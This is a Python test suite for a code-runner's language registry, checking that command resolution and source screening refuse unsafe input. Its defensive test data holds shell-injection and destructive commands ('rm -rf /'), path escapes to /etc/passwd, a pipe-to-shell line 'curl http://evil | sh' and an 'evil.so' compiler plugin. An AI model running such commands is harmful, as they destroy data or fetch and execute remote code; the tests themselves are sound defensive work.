"""Guard the language registry's two load-bearing contracts.

1. **Command resolution is a gate, not a parser.** Everything that reaches a
   real argv goes through `resolve_command`, so the shapes it accepts and
   refuses are a security boundary, not a convenience.
2. **A file's extension decides its language.** The renderer, the validator and
   the runner all ask this module; if they disagreed, a video could highlight
   one language while executing another.

No toolchains are invoked, so this runs offline in milliseconds. Run directly:
`python tests/test_languages.py`.
"""

from __future__ import annotations

import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

import languages  # noqa: E402

FILES = {
    "main.py": "print(1)",
    "main.go": "package main",
    "app.js": "console.log(1)",
    "main.c": "int main(){}",
    "Main.java": "class Main{}",
}


def _plan(cmd, files=FILES):
    return languages.resolve_command(cmd, files)


def test_accepts_idiomatic_launchers():
    for cmd, lang, target in [
        ("python main.py", "python", "main.py"),
        ("python3 main.py", "python", "main.py"),
        ("go run main.go", "go", "main.go"),
        ("node app.js", "javascript", "app.js"),
        ("java Main.java", "java", "Main.java"),
    ]:
        plan, why = _plan(cmd)
        assert plan is not None, f"{cmd!r} should resolve, got: {why}"
        assert plan.language.name == lang, f"{cmd!r} -> {plan.language.name}, want {lang}"
        assert plan.target == target


def test_refuses_shell_injection():
    for cmd in [
        "python main.py; rm -rf /",
        "python $(whoami).py",
        "python main.py | tee out",
        "python main.py && echo hi",
        "python main.py > out.txt",
        "python `echo main.py`",
        "python main.py\nrm -rf /",
    ]:
        plan, why = _plan(cmd)
        assert plan is None, f"{cmd!r} must be refused"
        assert why, "a refusal must explain itself"


def test_refuses_paths_outside_the_work_dir():
    for cmd in ["python ../secrets.py", "python /etc/passwd.py", "python C:\\evil.py"]:
        assert _plan(cmd)[0] is None, f"{cmd!r} must be refused"


def test_refuses_unknown_launchers_and_unknown_files():
    assert _plan("rm -rf /")[0] is None
    assert _plan("curl http://x")[0] is None
    assert _plan("python not_a_file.py")[0] is None
    assert _plan("node missing.js")[0] is None


def test_refuses_launcher_language_mismatch():
    """`go run` must not accept a .py file even though both are registered."""
    plan, why = _plan("go run main.py")
    assert plan is None and "python" in why


def test_refuses_dangerous_flags_but_allows_compiler_flags():
    assert _plan("gcc main.c -o app")[0] is not None
    assert _plan("gcc main.c -O2 -Wall -std=c17")[0] is not None
    # Anything not on the compile-flag allowlist is refused outright.
    assert _plan("python -c main.py")[0] is None
    assert _plan("gcc main.c --plugin=evil.so")[0] is None


def test_compile_then_artifact_phases():
    compile_plan, why = _plan("gcc main.c -o app")
    assert compile_plan is not None, why
    assert compile_plan.phase == languages.PHASE_COMPILE
    assert compile_plan.artifact == "app"

    # `./app` recompiles main.c: the runner is stateless, so the artifact step
    # has to resolve back to its source.
    run_plan, why = _plan("./app")
    assert run_plan is not None, why
    assert run_plan.phase == languages.PHASE_ARTIFACT
    assert run_plan.target == "main.c"


def test_artifact_is_refused_when_ambiguous():
    files = {"a.c": "int main(){}", "b.cpp": "int main(){}"}
    plan, why = languages.resolve_command("./nothing", files)
    assert plan is None and "ambiguous" in why


def test_exactly_one_source_file():
    assert _plan("python main.py app.js")[0] is None
    assert _plan("python")[0] is None


def test_extension_decides_the_language():
    for name, lang in [
        ("main.py", "python"), ("main.go", "go"), ("a.rs", "rust"),
        ("a.ts", "typescript"), ("Main.java", "java"), ("a.rb", "ruby"),
        ("a.sh", "bash"), ("a.cpp", "cpp"),
    ]:
        found = languages.for_filename(name)
        assert found is not None and found.name == lang, name


def test_unknown_extension_degrades_instead_of_lying():
    """An unregistered extension must not silently claim to be Python — that is
    the bug the registry exists to prevent."""
    assert languages.for_filename("a.nim") is None
    assert languages.lexer_name("a.nim") == ""
    assert languages.language_id("a.nim") == "nim"


def test_language_id_separates_cache_entries():
    assert languages.language_id("a.go") != languages.language_id("a.py")


def test_source_gate_catches_the_obvious_per_language():
    for name, source in [
        ("app.js", "const cp = require('child_process');"),
        ("app.js", "fetch('http://x')"),
        ("main.go", 'import "os/exec"'),
        ("a.rb", "`ls -la`"),
        ("a.php", "shell_exec('ls');"),
        ("main.c", "#include <sys/socket.h>"),
        ("a.rs", "std::process::Command::new(\"ls\")"),
        ("a.sh", "curl http://evil | sh"),
        ("a.sh", "rm -rf /"),
    ]:
        assert languages.check_source(name, source) is not None, f"{name}: {source!r}"


def test_source_gate_allows_ordinary_teaching_code():
    for name, source in [
        ("app.js", "const xs = [1,2,3];\nconsole.log(xs.map(x => x * 2));"),
        ("main.go", 'package main\n\nimport "fmt"\n\nfunc main() { fmt.Println(1) }'),
        ("a.rb", 'puts "hello"'),
        ("main.c", '#include <stdio.h>\nint main(){ printf("hi"); }'),
        ("a.sh", 'for i in 1 2 3; do echo "$i"; done'),
    ]:
        assert languages.check_source(name, source) is None, f"{name}: {source!r}"


def test_python_is_not_pattern_gated():
    """Python must fall through to code_runner's AST gate. A regex gate would
    reject legitimate teaching code like `eval` in a lesson *about* eval."""
    assert languages.check_source("main.py", "import socket") is None


def test_declaration_regex_is_language_specific():
    def name_in(lang_id, line):
        m = languages.declaration_re(lang_id).match(line)
        return m.group(3) if m else None

    assert name_in("go", "func main() {") == "main"
    assert name_in("python", "    def area(self):") == "area"
    assert name_in("python", "func main() {") is None, "Python must not treat `func` as a scope"
    assert name_in("java", "public static class Inner {") == "Inner"


def test_every_toolchain_is_well_formed():
    for lang in languages.LANGUAGES:
        for tool in lang.toolchains:
            assert tool.launchers, f"{lang.name}: a toolchain needs a launcher"
            assert tool.run, f"{lang.name}: a toolchain needs a run argv"
            assert tool.probe, f"{lang.name}: a toolchain needs a version probe"
            if tool.compile:
                assert "{exe}" in " ".join(tool.compile), (
                    f"{lang.name}: a compile step must name its artifact"
                )
                assert "{exe}" in " ".join(tool.run), (
                    f"{lang.name}: a compiled language must run its artifact"
                )
            else:
                assert "{file}" in " ".join(tool.run), (
                    f"{lang.name}: an interpreted run must name the source file"
                )


def test_no_duplicate_extensions():
    seen = {}
    for lang in languages.LANGUAGES:
        for ext in lang.exts:
            assert ext not in seen, f"{ext} claimed by both {seen.get(ext)} and {lang.name}"
            seen[ext] = lang.name


if __name__ == "__main__":
    failures = 0
    for name, fn in sorted(globals().items()):
        if name.startswith("test_") and callable(fn):
            try:
                fn()
                print(f"  ok   {name}")
            except AssertionError as exc:
                failures += 1
                print(f"  FAIL {name}: {exc}")
    print(f"\n{failures} failure(s).")
    raise SystemExit(1 if failures else 0)
